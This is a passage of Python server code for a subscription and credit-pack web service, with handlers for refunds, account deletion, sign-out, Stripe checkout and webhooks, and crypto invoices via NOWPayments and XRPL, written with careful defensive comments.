            f"email={auth.mask_email(provided_email)} email_sent={sent}\n"
        )
        _json_response(self, 200, {
            "ok": True,
            "mode": "payment",
            "message": (
                "The claim instrument has been re-sent to the address on file. "
                "It is the same instrument originally issued — no duplicate has been minted."
            ),
        })

    def _handle_refund_request(self) -> None:
        """Customer-initiated refund request — does NOT process the refund.

        The actual Stripe refund still happens manually in the dashboard.
        This endpoint exists so the customer has a self-serve way to put
        the request on the founder's desk without having to find an
        email address; it appends to a refund_requests.jsonl ledger and
        emails the founder via Resend. Reply to the customer is a
        formal-tone acknowledgement, not a promise of outcome.
        """
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        # Rate-limit so a single account cannot spam the ledger / inbox.
        allowed, retry = _anchor_limiter.check(f"refund:{auth.email_id(email)}")
        if not allowed:
            _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
            return
        length = _read_content_length(self)
        if length < 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        payload = {}
        if length > 0:
            try:
                payload = json.loads(self.rfile.read(length).decode("utf-8"))
            except (ValueError, RecursionError):
                payload = {}
        if not isinstance(payload, dict):
            payload = {}
        reason = ""
        if isinstance(payload.get("reason"), str):
            reason = payload["reason"][:500].strip()
        sub_id = subscriptions.stripe_subscription_id_for(email)
        # Append to ledger. It lives in the data directory, the same file
        # the founder's morning summary counts.
        ledger_path = Path(os.environ.get(
            "ORPHO_REFUND_LEDGER",
            str(DATA_DIR / "refund_requests.jsonl"),
        ))
        ledger_path.parent.mkdir(parents=True, exist_ok=True)
        row = {
            "ts": datetime.now(timezone.utc).isoformat(timespec="seconds"),
            "email": email,
            "stripe_sub": sub_id or "",
            "reason": reason,
        }
        try:
            with ledger_path.open("a") as f:
                f.write(json.dumps(row, separators=(",", ":")) + "\n")
        except OSError as e:
            sys.stderr.write(f"[refund-request] ledger write failed: {e}\n")
        # Notify founder via Resend so the request lands in the inbox.
        # HTML-escape every interpolation point — `reason` is customer-
        # controlled free text up to 500 chars; without escaping, a
        # malicious reason could embed tracking pixels or spoofed
        # internal-formatting content in the founder's mail client.
        # `email` and `sub_id` come from validated server state, but we
        # escape them defensively (cheap and matches the established
        # pattern in mailer.send_pack_gift_email).
        from html import escape as _h
        try:
            founder_to = os.environ.get("ORPHO_FOUNDER_EMAIL", "hello@orphograph.com")
            safe_email = _h(email)
            safe_sub = _h(sub_id or "(none on file)")
            safe_reason = _h(reason or "(none provided)").replace("\n", "<br>")
            mailer._send(
                founder_to,
                f"Orphograph — refund request from {auth.mask_email(email)}",
                f"Customer: {email}\nSubscription: {sub_id or '(none on file)'}\nReason:\n{reason or '(none provided)'}\n",
                f"<p><strong>Customer:</strong> {safe_email}</p>"
                f"<p><strong>Subscription:</strong> {safe_sub}</p>"
                f"<p><strong>Reason:</strong><br>{safe_reason}</p>",
                transactional=True,
                category="refund_request_internal",
            )
        except Exception as e:  # noqa: BLE001
            sys.stderr.write(f"[refund-request] founder notify failed: {type(e).__name__}\n")
        # Customer-facing acknowledgement in the formal voice.
        _json_response(self, 200, {
            "ok": True,
            "message": (
                "The request has been received and registered. "
                "A reply is issued within one business day."
            ),
        })

    def _handle_webhook_delete(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        wrong = _wrong_type_field(payload, "url")
        if wrong:
            _json_response(self, 400, {"error": f"{wrong} must be a string"})
            return
        url = _json_str(payload, "url").strip()
        ok = webhooks.delete(email=email, url=url)
        _json_response(self, 200 if ok else 404, {"ok": ok})

    def _sub_change_limited(self, email: str) -> bool:
        """Spend one token of the account's cancel/reactivate budget, or
        answer 429 and return True. Checked before any Stripe call.

        There is deliberately no "already in that state, skip the call"
        shortcut: the only recorded cancel_at_period_end comes from Stripe
        webhooks, which lag the live state and miss changes made in the
        Customer Portal. A stale "already cancelled" would answer 200 while
        Stripe keeps billing, which is worse than the call it saves."""
        allowed, retry_after = _sub_change_limiter.check(
            f"sub-change:{auth.email_id(email)}")
        if allowed:
            return False
        retry = int(retry_after) + 1
        _send_rate_limited(self, retry, {"error": "too many subscription changes",
                                         "retry_after_seconds": retry})
        return True

    def _handle_cancel_subscription(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        if self._sub_change_limited(email):
            return
        # Read once: the id sent to Stripe and the words sent back must be
        # about the same subscription.
        current = subscriptions.status_for(email) or {}
        sub_id = current.get("stripe_sub") or ""
        if not sub_id:
            _json_response(self, 404, {"error": "no active subscription found"})
            return
        result = stripe_api.cancel_at_period_end(sub_id)
        if not result.get("ok") and _stripe_has_no_such_subscription(result):
            # Stripe has no record of a subscription the ledger knows. Said
            # out loud every time: a key from the wrong mode or the wrong
            # account gives exactly this answer for a subscription that is
            # live and billing. Ids only, never the address.
            sys.stderr.write(
                f"[subscriptions] ALERT: Stripe has no record of a subscription the "
                f"ledger knows: {sub_id} (local status {current.get('status')!r}); "
                f"check the Stripe key's mode and account\n")
            if subscriptions.row_is_past_due(current):
                # Deleted at Stripe with the webhook that would have said so
                # missed. Stripe cannot bill it, and gives this answer on every
                # try, so answering 503 left a past-due account unable to
                # subscribe again: checkout refuses it until it cancels. It is
                # recorded as ended, which is what it is.
                subscriptions.record_not_at_stripe(current, email)
                _json_response(self, 200, {
                    "ok": True,
                    "message": "This subscription had already ended, so it will not renew.",
                })
                return
            # An ACTIVE row is never rewritten on this answer (bundle review
            # round 1): ending it locally on a key mismatch would take the
            # subscriber's access while Stripe kept charging. Fall through to
            # the 503 the caller can retry, recording nothing.
        if not result.get("ok"):
            _json_response(self, 503, {"error": "stripe error", "detail": result.get("error")})
            return
        message = "Subscription will end at the period boundary; you keep access until then."
        if subscriptions.row_is_past_due(current):
            # A past-due subscription gives no access, so none is promised.
            # The request ends it at the period boundary; it does not take
            # back the payment that is already due.
            message = ("Subscription will end at the period boundary and will not renew. "
                       "The payment that is past due may still be retried until then.")
        _json_response(self, 200, {"ok": True, "message": message})

    def _handle_reactivate_subscription(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        if self._sub_change_limited(email):
            return
        sub_id = subscriptions.stripe_subscription_id_for(email)
        if not sub_id:
            _json_response(self, 404, {"error": "no subscription found"})
            return
        result = stripe_api.reactivate(sub_id)
        if not result.get("ok"):
            _json_response(self, 503, {"error": "stripe error", "detail": result.get("error")})
            return
        _json_response(self, 200, {"ok": True, "message": "Subscription reactivated."})

    def _handle_account_delete(self) -> None:
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        # Stop the billing BEFORE anything is tombstoned. Once the tombstones
        # are written the email no longer resolves to its subscription, so
        # cancel-subscription answers 404 and the customer has no way left to
        # stop being charged for an account that no longer exists. That is
        # what happened before this check: delete made no Stripe call at all.
        # So if Stripe cannot be told, the account is left exactly as it was.
        #
        # Every subscription the address holds, each by its own newest row.
        # One address can hold several (checkout does not ask whether the
        # buyer already subscribes), and reading only the newest row of all
        # cancelled one and left the rest billing, or, when an old one's
        # `canceled` row landed last, reported the billing as ended.
        outcomes = []
        for row in subscriptions.subscriptions_for(email):
            sub_id = row["stripe_sub"]
            if row.get("status") in subscriptions.ENDED_STATUSES:
                # Stripe refuses to change a subscription that has already
                # ended, and asking would block this deletion for good.
                outcomes.append({"stripe_sub": sub_id, "outcome": "already_ended", "why": "ended"})
                continue
            result = stripe_api.cancel_at_period_end(sub_id)
            if result.get("ok"):
                outcomes.append({"stripe_sub": sub_id, "outcome": "cancel_at_period_end",
                                 "period_end": _period_end_day(row)})
                continue
            if _stripe_has_no_such_subscription(result):
                # Deleted in the Stripe dashboard, say, with the webhook that
                # would have told us missed. Stripe cannot bill a subscription
                # it does not have, and it gives this answer on every try, so
                # treating it as a failure meant this person could never
                # delete their account.
                outcomes.append({"stripe_sub": sub_id, "outcome": "already_ended",
                                 "why": "not_at_stripe"})
                continue
            outcomes.append({"stripe_sub": sub_id, "outcome": "failed",
                             "detail": result.get("error")})
            # Stop at the first failure. A retry sends the cancels already made
            # again, which Stripe accepts, and an outage then costs one timeout
            # rather than one per subscription. Nothing in the account changes,
            # but a subscription cancelled before this one failed stays set not
            # to renew at Stripe, so the words must not say nothing changed.
            stopped = sum(1 for o in outcomes if o["outcome"] == "cancel_at_period_end")
            if stopped:
                changed = (f"Your account is unchanged, but {stopped} of your subscriptions "
                           + ("was" if stopped == 1 else "were")
                           + " already set not to renew before the failure, and stays that way.")
            else:
                changed = "Nothing was changed."
            _json_response(self, 503, {
                "error": "stripe error",
                "detail": result.get("error"),
                "subscriptions": outcomes,
                "message": (
                    "Your account was not deleted, because the payment provider did "
                    "not confirm that your subscription was stopped. Deleting the "
                    "account first would leave the subscription renewing with no "
                    f"account to cancel it from. {changed} Try again in a few minutes."
                ),
            })
            return
        billing = _billing_summary(outcomes)
        result = gdpr.delete_for_email(email)
        # Every way into the account ends here, not only this browser's
        # session: a session on another device and the API key stayed live
        # after a delete, still answering as the deleted email.
        sessions_revoked = auth.revoke_all_sessions(email)
        api_key_revoked = api_keys.revoke(email)
        body = json.dumps({
            "ok": True,
            "email": email,
            "events_appended": result["events_appended"],
            "sessions_revoked": sessions_revoked,
            "api_key_revoked": api_key_revoked,
            "billing": billing,
            "message": (
                "Your data has been marked for deletion. Append-only ledgers retain "
                "the deletion event for audit purposes; the email no longer resolves "
                "to any active state. " + billing["detail"]
            ),
        }, indent=2).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Set-Cookie", auth.clear_session_cookie(secure=COOKIE_SECURE))
        _security_headers(self)
        self.end_headers()
        self.wfile.write(body)

    def _handle_signout(self) -> None:
        cookies = SimpleCookie()
        cookies.load(self.headers.get("Cookie", "") or "")
        sid = cookies.get(auth.cookie_name(COOKIE_SECURE)) or cookies.get("orpho_sid") or cookies.get("__Host-orpho_sid")
        # No cookie means no scan and no write, so it is neither counted nor
        # refused. A cookie is revoked only when it is a live session: a
        # `revoked` row for anything else is ledger growth that every later
        # session lookup has to read past. Liveness is decided before the
        # bucket is asked, so a real sign-out is never refused because other
        # people's junk cookies from the same address emptied it.
        if sid and sid.value:
            if auth.session_email(sid.value):
                auth.revoke_session(sid.value)
            else:
                allowed, wait = _signout_miss_limiter.check(f"signout:{self._client_key()}")
                if not allowed:
                    # Cleared on the refused answer too: both shipped clients
                    # (account.js, statusbar.js) ignore the status and go home,
                    # so this is what signs the browser out.
                    _send_rate_limited(self, int(wait) + 1, {"error": "too many requests"},
                                       headers=(("Set-Cookie", auth.clear_session_cookie(
                                           secure=COOKIE_SECURE)),))
                    return
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Set-Cookie", auth.clear_session_cookie(secure=COOKIE_SECURE))
        body = json.dumps({"ok": True}).encode("utf-8")
        self.send_header("Content-Length", str(len(body)))
        _security_headers(self)
        self.end_headers()
        self.wfile.write(body)

    def _handle_logout_all(self) -> None:
        """Revoke every session for the signed-in email (log out of all
        devices) and clear the current browser's cookie. Session-gated POST;
        SameSite=Lax on the session cookie blocks cross-site invocation."""
        email = self._session_email()
        if not email:
            _json_response(self, 401, {"error": "not authenticated"})
            return
        # Rate-limit per account, matching every other authenticated /api/me POST
        # (security review 2026-06-22) — bounds ledger-append churn from a
        # logout-all loop and restores parity with the sibling handlers.
        allowed, retry = _anchor_limiter.check(f"logout-all:{auth.email_id(email)}")
        if not allowed:
            _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
            return
        n = auth.revoke_all_sessions(email)
        body = json.dumps({"ok": True, "sessions_revoked": n}).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Set-Cookie", auth.clear_session_cookie(secure=COOKIE_SECURE))
        _security_headers(self)
        self.end_headers()
        self.wfile.write(body)

    def _handle_stripe_session_status(self) -> None:
        """GET /api/stripe/session?id=cs_... — read-only lookup for the
        post-Checkout confirmation page.

        Returns a small, safe subset of the Stripe Session object:
          { id, payment_status, mode, customer_email, amount_total, currency }

        Used by web/buy.js after Stripe redirects the buyer to
        /buy.html?stripe_session=cs_...&status=success. The webhook is the
        source of truth for credit issuance — this endpoint exists only so
        the buyer sees something specific instead of a generic page while
        the webhook is in flight.
        """
        if not stripe_api.is_configured():
            _json_response(self, 503, {"error": "Stripe not configured"})
            return
        from urllib.parse import parse_qs, urlparse
        query = parse_qs(urlparse(self.path).query)
        sid_list = query.get("id", [])
        sid = sid_list[0] if sid_list else ""
        # Stripe session IDs are cs_test_… or cs_live_… plus alphanumerics
        if not sid or not sid.startswith("cs_") or len(sid) > 256 or not _ascii_word(sid):
            _json_response(self, 400, {"error": "invalid session id"})
            return
        # Light rate-limit so this can't be used as a session-id oracle. After
        # the shape check: a malformed id costs nothing, so a page that sent a
        # bad value does not spend the buyer's budget for a real lookup.
        allowed, retry = self._lookup_allowed(
            _session_lookup_limiter, f"stripe-session:{self._client_key()}")
        if not allowed:
            _send_rate_limited(self, int(retry) + 1, {"error": "rate limit exceeded"})
            return
        result = stripe_api._request("GET", f"/checkout/sessions/{sid}")
        if not result.get("ok"):
            status = result.get("status", 502)
            _json_response(self, status if status in (400, 404) else 502, {"error": result.get("error", "stripe error")})
            return
        data = result.get("data") or {}
        # Whitelist what we expose — never echo Stripe's full session blob
        _json_response(self, 200, {
            "id": data.get("id"),
            "payment_status": data.get("payment_status"),
            "status": data.get("status"),
            "mode": data.get("mode"),
            "customer_email": (data.get("customer_details") or {}).get("email") or data.get("customer_email"),
            "amount_total": data.get("amount_total"),
            "currency": data.get("currency"),
        })

    def _handle_stripe_checkout(self) -> None:
        """Create a Stripe Checkout Session and return its hosted URL.

        Request body (JSON):
            { "plan": "pack" | "pro", "email"?: "user@example.com" }

        Response:
            200 → { "url": "https://checkout.stripe.com/c/pay/cs_..." }
            400 → { "error": "..." }
            429 → if the per-IP rate limit is exceeded
            503 → if Stripe is not configured

        The buyer's browser redirects to the `url`. After payment, Stripe
        sends a `checkout.session.completed` webhook to /api/stripe/webhook,
        which mints the Pack code or activates the subscription.
        """
        if not stripe_api.is_configured():
            _json_response(self, 503, {"error": "Stripe is not configured on this server"})
            return
        if ORPHO_DISABLE_CHECKOUT:
            _json_response(self, 503, {"error": "Checkout is temporarily disabled"})
            return

        # Rate-limited so a loop cannot create unbounded cs_… sessions against
        # our Stripe API quota. Checkout's own bucket, not the anchor one: see
        # _checkout_limiter. Per-IP-prefix key.
        allowed, retry_after = _checkout_limiter.check(f"stripe:{self._client_key()}")
        if not allowed:
            _send_rate_limited(self, int(retry_after) + 1, {
                "error": "rate limit exceeded",
                "retry_after_seconds": int(retry_after) + 1,
            })
            return

        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        wrong = _wrong_type_field(payload, "plan", "email")
        if wrong:
            _json_response(self, 400, {"error": f"{wrong} must be a string"})
            return

        plan = _json_str(payload, "plan").strip().lower()
        email = _json_str(payload, "email").strip()
        if "@" in email and needs_lowercase(email):
            # The buyer's address is where the claim code is mailed: refused
            # before any Stripe call.
            _refuse_email_needs_lowercase(self)
            return
        session_metadata: dict[str, str] = {}
        if plan == "pack":
            price_env, mode = "STRIPE_PRICE_PACK", "payment"
            # Every pack session carries its explicit credit count, read back
            # by the webhook, so a grant never depends on the PACK_CREDIT_COUNT
            # default. Ladder of 2026-11-04 (founder decision): Writer Pack is
            # 25 anchors, the Pack of 200 is 200.
            session_metadata = {"credit_count": "25", "plan": "pack"}
        elif plan in ("pack50", "pack_50"):
            price_env, mode = "STRIPE_PRICE_PACK50", "payment"
            session_metadata = {"credit_count": "200", "plan": "pack50"}
        elif plan in ("pro", "sub", "subscription", "standing", "standing_order"):
            price_env, mode = "STRIPE_PRICE_SUB", "subscription"
        else:
            _json_response(self, 400, {"error": "plan must be 'pack', 'pack50' or 'pro'"})
            return
        # Founder decision 2026-09-27 (2A): an account that already subscribes
        # is not sold a second subscription. Only the signed-in account's own
        # address is checked: answering for a typed address would tell anyone
        # whether that address subscribes. Payment-link subscriptions never
        # reach here; the webhook flags a second one (stripe_webhook).
        if mode == "subscription":
            holder = self._session_email()
            if holder and subscriptions.is_active(holder):
                _json_response(self, 409, {
                    "error": "This account already has an active subscription.",
                    "detail": "Manage it from your account page; nothing was charged.",
                })
                return
            # A past-due subscription is one whose payment is still being
            # retried: a second one would be billed on top of it the day the
            # retry succeeds (founder decision 2026-09-28). The buy page shows
            # `error` alone, so the way out is named there.
            if holder and subscriptions.is_past_due(holder):
                _json_response(self, 409, {
                    "error": ("This account has a subscription that is past due. "
                              "You can cancel it from your account page."),
                    "detail": "Nothing was charged.",
                })
                return
        price_id = os.environ.get(price_env, "")
        if not price_id:
            _json_response(self, 503, {
                "error": f"Stripe price not configured ({price_env} unset)",
            })
            return

        # Build absolute success/cancel URLs. SITE_URL is the authoritative
        # source in production; the loopback fallback is dev-only. We fail
        # closed if SITE_URL is unset in a production environment (per the
        # hardening review — relying on Host header is a proxy/SSRF foot-gun).
        site = os.environ.get("SITE_URL", "").rstrip("/")
        if not site:
            host = self.headers.get("Host", "")
            is_loopback = host.startswith("127.") or host.startswith("localhost") or host.startswith("[::1]")
            if os.environ.get("ORPHO_ENV", "").lower() == "production" and not is_loopback:
                sys.stderr.write("[stripe] SITE_URL not set in production; refusing to build success_url from Host header\n")
                _json_response(self, 503, {"error": "checkout misconfigured (SITE_URL unset)"})
                return
            scheme = "http" if is_loopback else "https"
            site = f"{scheme}://{host or 'orphograph.com'}"
        success_url = f"{site}/buy?stripe_session={{CHECKOUT_SESSION_ID}}&status=success"
        cancel_url = f"{site}/?stripe=canceled"

        result = stripe_api.create_checkout_session(
            price_id=price_id,
            mode=mode,
            success_url=success_url,
            cancel_url=cancel_url,
            customer_email=email if "@" in email else "",
            metadata=session_metadata,
        )
        if not result.get("ok"):
            _json_response(self, 503, {"error": result.get("error", "stripe error")})
            return
        data = result.get("data") or {}
        Handler._record_demand(self,
            "checkout_created", auth_path="none", surface="stripe",
            outcome="success")
        _json_response(self, 200, {
            "url": data.get("url"),
            "session_id": data.get("id"),
        })

    def _handle_stripe_webhook(self) -> None:
        length = _read_content_length(self)
        if length < 0 or length > MAX_WEBHOOK_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        payload = self.rfile.read(length) if length > 0 else b""
        sig_header = self.headers.get("Stripe-Signature", "")
        if not STRIPE_WEBHOOK_SECRET:
            if not ALLOW_UNSIGNED_WEBHOOK_PROBE:
                sys.stderr.write("[webhook] STRIPE_WEBHOOK_SECRET not set; rejecting unsigned webhook\n")
                _json_response(self, 503, {"error": "webhook not configured"})
                return
            # Stripe's webhook URL validation POSTs a probe before registration.
            # Returning 503 fails their reachability check ("URL couldn't be
            # reached / not active"). 200 with a clear log line keeps the URL
            # "alive" enough for Stripe to accept it, while signed real events
            # would still be rejected as soon as the secret is configured.
            sys.stderr.write("[webhook] STRIPE_WEBHOOK_SECRET not set; accepting probe but discarding event\n")
            _json_response(self, 200, {"ok": False, "reason": "webhook not configured yet — probe accepted"})
            return
        if not stripe_webhook.verify_signature(payload, sig_header, STRIPE_WEBHOOK_SECRET):
            _json_response(self, 400, {"error": "invalid signature"})
            return
        result = stripe_webhook.handle_event(payload)
        for demand_event, demand_auth_path, demand_paid in stripe_webhook.demand_events(result):
            Handler._record_demand(self,
                demand_event, auth_path=demand_auth_path,
                surface="stripe", outcome="success", authenticated=True,
                paid=demand_paid)
        _json_response(self, 200, result)

    # ---------- NOWPayments (non-custodial crypto checkout) ----------

    def _handle_nowpayments_webhook(self) -> None:
        """IPN: NOWPayments POSTs payment-state updates.

        HMAC-SHA512 signature in `x-nowpayments-sig` header is verified
        against NOWPAYMENTS_IPN_SECRET before any state change.
        """
        length = _read_content_length(self)
        if length < 0 or length > MAX_WEBHOOK_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        payload = self.rfile.read(length) if length > 0 else b""
        sig_header = self.headers.get("x-nowpayments-sig", "") or self.headers.get(
            "X-Nowpayments-Sig", ""
        )
        if not NOWPAYMENTS_IPN_SECRET:
            sys.stderr.write(
                "[nowpayments_webhook] NOWPAYMENTS_IPN_SECRET not set; rejecting IPN\n"
            )
            _json_response(self, 503, {"error": "webhook not configured"})
            return
        if not sig_header:
            _json_response(self, 400, {"error": "missing signature"})
            return
        if not nowpayments_webhook.verify_signature(payload, sig_header, NOWPAYMENTS_IPN_SECRET):
            _json_response(self, 400, {"error": "invalid signature"})
            return
        result = nowpayments_webhook.handle_event(payload)
        if result.get("ok") and result.get("claim_code_minted"):
            Handler._record_demand(self,
                "payment_confirmed", auth_path="pack", surface="nowpayments",
                outcome="success", authenticated=True, paid=True)
            Handler._record_demand(self,
                "entitlement_activated", auth_path="pack", surface="nowpayments",
                outcome="success", authenticated=True, paid=True)
        _json_response(self, 200, result)

    def _handle_nowpayments_create(self) -> None:
        """Buyer-initiated: create an invoice and return its hosted URL.

        Body: {"currency": "usdc", "plan": "writer_pack"|"pack_50", "email": "<optional>"}
        Returns 200 {url, order_id} on success, 503 when not configured.
        """
        if ORPHO_DISABLE_CHECKOUT:
            _json_response(self, 503, {"error": "checkout disabled"})
            return
        if not nowpayments_api.is_configured():
            _json_response(self, 503, {
                "ok": False, "reason": "nowpayments_not_configured",
                "error": "Crypto checkout is not currently enabled.",
            })
            return
        # Rate-limited like the Stripe checkout: an unauthenticated create hits
        # the NOWPayments /invoice API, so an unthrottled caller could mint
        # unlimited real hosted invoices and exhaust the merchant quota. Same
        # checkout bucket (see _checkout_limiter), its own key. Per-IP-prefix.
        allowed, retry_after = _checkout_limiter.check(f"nowpay:{self._client_key()}")
        if not allowed:
            _send_rate_limited(self, int(retry_after) + 1, {
                "error": "rate limit exceeded",
                "retry_after_seconds": int(retry_after) + 1,
            })
            return
        length = _read_content_length(self)
        if length < 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        raw = self.rfile.read(length) if length > 0 else b""
        try:
            body = json.loads(raw.decode("utf-8")) if raw else {}
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "bad json"})
            return
        if not isinstance(body, dict):
            _json_response(self, 400, {"error": "bad json shape"})
            return
        currency = str(body.get("currency", "")).strip().lower()
        plan = str(body.get("plan", "")).strip().lower()
        email = str(body.get("email", "")).strip()
        if plan not in nowpayments_api.PLANS:
            _json_response(self, 400, {"error": "unknown plan"})
            return
        if currency not in nowpayments_api.SUPPORTED_CURRENCIES:
            _json_response(self, 400, {"error": "unsupported currency"})
            return
        # Email is REQUIRED: the claim code is delivered by email and the
        # webhook refuses to mint a Pack for an order carrying no customer
        # email. A blank email here would mean a paid (irreversible) crypto
        # order that can never receive its code, so fail closed before the
        # invoice is created.
        if not email or "@" not in email or len(email) > 254:
            _json_response(self, 400, {
                "error": "A valid email is required — it is where we send your claim code.",
            })
            return
        if needs_lowercase(email):
            _refuse_email_needs_lowercase(self)
            return
        plan_meta = nowpayments_api.PLANS[plan]
        # Order id is opaque + unguessable so retries/lookups are safe to leak
        # in URLs. We embed the plan token (np_<plan>_<rand>) so the IPN — which
        # echoes order_id verbatim — can recover which pack was bought even if
        # order_description is dropped. `plan` is a validated PLANS key above,
        # so it is a safe, fixed-vocabulary token. Stays well under the 64-char
        # order_id cap (np_pack_50_ + ~14 = ~25).
        order_id = f"np_{plan}_" + secrets.token_urlsafe(10)
        result = nowpayments_api.create_invoice(
            amount_usd=float(plan_meta["price_usd"]),
            currency=currency,
            order_id=order_id,
            customer_email=email,
            plan=plan,
        )
        if not result.get("ok"):
            _json_response(self, 503, {
                "ok": False,
                "error": "Crypto payment provider unavailable.",
                "reason": result.get("reason", ""),
            })
            return
        data = result.get("data") or {}
        invoice_url = (
            data.get("invoice_url")
            or data.get("invoiceUrl")
            or data.get("url")
            or ""
        )
        if not invoice_url:
            _json_response(self, 503, {
                "ok": False,
                "error": "Payment provider returned no invoice URL.",
            })
            return
        Handler._record_demand(self,
            "checkout_created", auth_path="none", surface="nowpayments",
            outcome="success")
        _json_response(self, 200, {
            "ok": True,
            "url": invoice_url,
            "order_id": order_id,
            "plan": plan,
            "currency": currency,
        })

    # ---------- XRPL (receive-only RLUSD rail, server/xrpl_pay.py) ----------

    def _handle_xrpl_invoice_create(self) -> None:
        """Buyer-initiated: quote a pack in RLUSD and hand back where to pay.

        Body: {"plan": "writer_pack"|"pack_50", "email": "<required>"}.
        Routed only while xrpl_pay.armed(). Same gates as the NOWPayments
        create: checkout switch, the checkout rate bucket (its own key), the
        body cap, and a required email (the claim code is mailed there).
        """
        if ORPHO_DISABLE_CHECKOUT:
            _json_response(self, 503, {"error": "checkout disabled"})
            return
        allowed, retry_after = _checkout_limiter.check(f"xrpl:{self._client_key()}")
        if not allowed:
            _send_rate_limited(self, int(retry_after) + 1, {
                "error": "rate limit exceeded",
                "retry_after_seconds": int(retry_after) + 1,
            })
            return
        length = _read_content_length(self)
        if length < 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        raw = self.rfile.read(length) if length > 0 else b""
        try:
            body = json.loads(raw.decode("utf-8")) if raw else {}
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "bad json"})
            return
        if not isinstance(body, dict):
            _json_response(self, 400, {"error": "bad json shape"})
            return
        plan = str(body.get("plan", "")).strip().lower()
        email = str(body.get("email", "")).strip()
        if plan not in xrpl_pay.plans():
            _json_response(self, 400, {"error": "unknown plan"})
            return
        if not email or "@" not in email or len(email) > 254:
            _json_response(self, 400, {
                "error": "A valid email is required — it is where we send your claim code.",
            })
            return
        if needs_lowercase(email):
            _refuse_email_needs_lowercase(self)
            return
        try:
            record = xrpl_pay.create_invoice(plan, email)
        except (OSError, RuntimeError) as e:
            sys.stderr.write(f"[xrpl_pay] invoice not created: {type(e).__name__}\n")
            _json_response(self, 503, {"ok": False, "error": "XRPL checkout unavailable."})
            return
        Handler._record_demand(self,
            "checkout_created", auth_path="none", surface="xrpl", outcome="success")
        _json_response(self, 200, {
            "ok": True,
            "invoice_id": record["invoice_id"],
            "plan": plan,
            "credits": record["credits"],
            "expires_at": xrpl_pay.public_view(record, "skipped")["expires_at"],
            "pay": xrpl_pay.pay_instructions(record),
            "status_url": f"/api/xrpl/invoice/{record['invoice_id']}",
        })

    def _handle_xrpl_invoice_status(self, invoice_id: str) -> None:
        """Status poll; also runs one bounded, throttled ledger check.

        PRIVACY CONTRACT, as /api/nowpayments/order/: never the email, never
        the claim code. A node failure answers verification "unavailable"
        with the stored state unchanged, never "unpaid"."""
        if not xrpl_pay.INVOICE_ID_RE.match(invoice_id):
            _json_response(self, 400, {"error": "invalid invoice id"})
            return
        allowed, retry = self._lookup_allowed(
            _status_limiter, f"xrplstat:{self._client_key()}")
        if not allowed:
            _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
            return
        try:
            outcome = xrpl_pay.check_invoice(invoice_id)
        except KeyError:
            _json_response(self, 404, {"error": "unknown invoice"})
            return
        except OSError as e:
            sys.stderr.write(f"[xrpl_pay] invoice store unreadable: {type(e).__name__}\n")
            _json_response(self, 503, {"error": "invoice store unavailable"})
            return
        if outcome["minted"]:
            Handler._record_demand(self,
                "payment_confirmed", auth_path="pack", surface="xrpl",
                outcome="success", authenticated=True, paid=True)
            Handler._record_demand(self,
                "entitlement_activated", auth_path="pack", surface="xrpl",
                outcome="success", authenticated=True, paid=True)
        _json_response(self, 200, xrpl_pay.public_view(
            outcome["record"], outcome["verification"], outcome["reason"]))


# The site's stylesheet links, taken ONCE from the error template — the single
# place those ?v= pins live. Server-built pages reuse them instead of carrying
# a second list to drift. Empty would mean an unstyled page with no error, so
# fail at import, loudly, if the template ever stops yielding any.
_SITE_STYLESHEET_LINKS = "\n".join(re.findall(
    r'<link\b[^>]*\brel="stylesheet"[^>]*>', Handler.error_message_format))
if not _SITE_STYLESHEET_LINKS:
    raise RuntimeError("error_message_format yields no stylesheet links")


def _owned_sources_for_email(email: str) -> set[str]:
    """The source tag this account's session anchors carry (sub:<email_id>).

    API-key tags (api:<key[:10]>) are not listed: whether a key prefix is this
    account's depends on when the receipt was made, so _receipt_belongs_to
    resolves them per receipt through api_keys.prefix_owner."""
    if not email:
        return set()
    return {"sub:" + auth.email_id(email)}


def _receipt_ownership_context(email: str) -> tuple[str, set[str], dict]:
    """Build once per list/count, rather than rescan the key ledger per row."""
    return (auth.email_id(email), _owned_sources_for_email(email),
            api_keys.prefix_issuers())


def _receipt_belongs_to(rec: dict, email: str, *,
                        context: tuple[str, set[str], dict] | None = None) -> bool:
    """Account identity wins; a private legacy owner wins; then the legacy
    source tag. An api: tag belongs to the one account that held a key with
    that prefix when the receipt was made; an ambiguous prefix denies."""
    if not email:
        return False
    account_id, sources, issuers = (context if context is not None
                                    else _receipt_ownership_context(email))
    if "account_id" in rec:
        return bool(account_id) and rec["account_id"] == account_id
